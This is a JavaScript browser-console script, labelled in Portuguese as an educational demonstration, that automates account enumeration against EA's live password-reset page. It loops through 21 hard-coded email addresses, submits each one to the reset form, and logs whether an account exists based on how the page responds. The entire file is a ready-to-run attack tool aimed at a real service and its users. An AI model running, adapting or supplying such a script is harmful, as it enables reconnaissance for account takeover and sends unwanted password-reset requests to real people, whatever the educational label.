// == Script de Enumeração de Contas EA - Demonstração Educacional ==
const emails = [
    "noobalgc978@outlook.com",
    "usere250745@hotmail.com",
    "demo6w89493@hotmail.com",
    "test23r4608@test.com",
    "eavrx9008@outlook.com",
    "origin90b4689@yahoo.com",
    "demoeti5360@outlook.com",
    "provuuj7ji11998@protonmail.com",
    "admin913195143@hotmail.com",
    "pro9rftdc12231@test.com",
    "originfgybh7907@protonmail.com",
    "test7hbgn4047@yahoo.com",
    "fakeddha5y2102@yahoo.com",
    "sajuidnhusa989a@gmail.com",
    "proiysq6271@ea.com",
    "earkfnjfoe2363@yahoo.com",
    "proep048672@outlook.com",
    "noob55cyqk8245@hotmail.com",
    "prox8c55422@outlook.com",
    "eaw5gkr62393@ea.com",
    "earajiyl7x8969@protonmail.com"
];

let currentIndex = 0;

async function sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

function navigateToReset() {
    console.log("%c[EA] Carregando nova sessão...", "color: orange; font-weight: bold");
    window.location.href = "https://signin.ea.com/p/juno/resetPassword";
}

async function checkIfInputExists() {
    return !!document.querySelector('input#email[name="email"]');
}

async function submitEmail(email) {
    const input = document.querySelector('input#email');
    if (!input) {
        console.log("%c[ERRO] Campo de email não encontrado, recarregando sessão...", "color: red");
        navigateToReset();
        return false;
    }

    input.value = email;
    input.dispatchEvent(new Event('input', { bubbles: true }));
    input.dispatchEvent(new Event('change', { bubbles: true }));
    input.dispatchEvent(new Event('blur', { bubbles: true }));

    const nextBtn = document.getElementById('nextBtn');
    if (nextBtn) {
        nextBtn.click();
        console.log(`%c[TESTANDO] ${email}`, "color: yellow");
    } else {
        console.log("%c[AVISO] Botão Avançar não encontrado, tentando enviar formulário...", "color: red");
        const form = input.closest('form');
        if (form) form.submit();
    }

    await sleep(6500);

    const inputStillThere = await checkIfInputExists();

    if (!inputStillThere) {
        console.log(`%c[CONTA ENCONTRADA] ${email}`, "color: lime; font-size: 18px; font-weight: bold");
        setTimeout(navigateToReset, 1500);
        return true;
    } else {
        console.log(`%c[CONTA INEXISTENTE] ${email}`, "color: gray");
        return false;
    }
}

async function startEnumeration() {
    console.log("%c=== INICIANDO DEMONSTRAÇÃO DE ENUMERAÇÃO EA ===", "color: red; font-size: 20px");

    if (!document.querySelector('input#email')) {
        navigateToReset();
        await sleep(9000);
    }

    while (currentIndex < emails.length) {
        const email = emails[currentIndex];
        console.log(`%c[Progresso] ${currentIndex + 1}/${emails.length}`, "color: cyan");

        const found = await submitEmail(email);
        currentIndex++;

        if (!found) {
            await sleep(1500);
        } else {
            await sleep(9000);
        }
    }

    console.log("%c=== DEMONSTRAÇÃO FINALIZADA ===", "color: cyan");
}

// Inicia o processo
startEnumeration();

